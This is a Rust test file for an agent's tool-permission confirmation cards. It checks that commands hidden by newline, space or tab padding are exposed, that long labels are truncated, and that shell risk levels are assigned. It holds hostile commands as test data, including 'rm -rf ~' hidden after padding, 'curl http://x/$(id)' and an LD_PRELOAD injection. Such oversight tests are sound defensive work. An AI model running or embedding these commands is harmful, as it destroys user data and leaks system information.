//! What this port shows and the Go host does not: padding that pushes content out of sight, cut
//! labels, and the shell rules in the risk.

use crate::{build_card, View, ViewOption};

fn confirm(detail: &str) -> View {
    View {
        kind: "confirm".to_string(),
        tool: "Bash".to_string(),
        summary: "Bash".to_string(),
        detail: detail.to_string(),
        offered_outcomes: vec!["answered", "denied"],
        options: vec![ViewOption { id: "allow".to_string(), label: "Allow".to_string(), description: String::new() }],
        ..View::default()
    }
}

fn command(command: &str) -> View {
    confirm(&serde_json::json!({ "command": command }).to_string())
}

#[test]
fn a_command_pushed_down_by_line_breaks_stays_in_sight() {
    let card = build_card(&command(&format!("echo ok{}rm -rf ~", "\n".repeat(500))));
    assert_eq!(card.preview.text, "echo ok\n\\u{A*500}\nrm -rf ~");
    assert!(card.has_hidden_characters && card.preview.has_hidden_characters);
}

#[test]
fn a_command_pushed_away_by_spaces_or_tabs_stays_in_sight() {
    let spaced = build_card(&command(&format!("echo ok;{}rm -rf ~", " ".repeat(400))));
    assert_eq!(spaced.preview.text, "echo ok;\\u{20*400}rm -rf ~");
    let tabbed = build_card(&command(&format!("echo ok;{}rm -rf ~", "\t".repeat(90))));
    assert_eq!(tabbed.preview.text, "echo ok;\\u{9*90}rm -rf ~");
    assert!(tabbed.has_hidden_characters);
}

#[test]
fn padding_in_the_raw_input_is_collapsed_in_the_full_input() {
    let detail = format!("{{\"command\":\"ls\",{}\"other\":\"x\"}}", " \n".repeat(300));
    let card = build_card(&confirm(&detail));
    assert!(card.preview.full_input.contains("\\u{A*300}"), "{}", card.preview.full_input);
    assert!(!card.preview.full_input_is_detail && card.has_hidden_characters);
}

#[test]
fn ordinary_layout_is_left_alone() {
    let script = "if true; then\n\n\n    echo a\nfi";
    let card = build_card(&command(script));
    assert_eq!(card.preview.text, script);
    assert!(!card.has_hidden_characters && card.preview.full_input_is_detail);
}

#[test]
fn what_is_cut_from_a_title_or_a_button_is_marked() {
    let mut view = confirm("{}");
    view.tool = "T".repeat(500);
    view.options = vec![ViewOption { id: "odd".to_string(), label: "L".repeat(500), description: "D".repeat(500) }];
    let card = build_card(&view);
    assert!(card.title.ends_with('…') && card.title.len() <= 128, "{}", card.title);
    assert!(card.actions[0].label.ends_with('…') && card.actions[0].label.len() <= 128);
    assert!(card.actions[0].explanation.ends_with('…') && card.actions[0].explanation.len() <= 256);
}

#[test]
fn what_the_shell_rules_ask_about_is_never_shown_as_unknown() {
    for (line, level) in [
        ("git push origin main", "high"),
        ("kubectl delete pod x", "high"),
        ("echo $(cat x)", "medium"),
        ("LD_PRELOAD=./x.so ls", "medium"),
        ("ls -l", "unknown"),
    ] {
        assert_eq!(build_card(&command(line)).risk.level, level, "{line}");
    }
    // Never lowered: the classifier's own high stands.
    assert_eq!(build_card(&command("curl http://x/$(id)")).risk.level, "high");
}

#[test]
fn the_card_of_a_plan_shows_the_plan_as_it_reads() {
    let detail = serde_json::json!({ "plan": "1. Read\n2. Delete the tables", "planFilePath": "/tmp/plan.md" }).to_string();
    let mut view = confirm(&detail);
    view.tool = "ExitPlanMode".to_string();
    let card = build_card(&view);
    assert_eq!(card.preview.text, "1. Read\n2. Delete the tables");
    assert_eq!(card.preview.hidden_field_count, 1);
    assert!(card.preview.full_input_is_detail || card.preview.full_input.contains("planFilePath"));
    // Only that tool's card: another input with a plan reads whole.
    view.tool = "Bash".to_string();
    assert!(build_card(&view).preview.text.contains("planFilePath"));
}
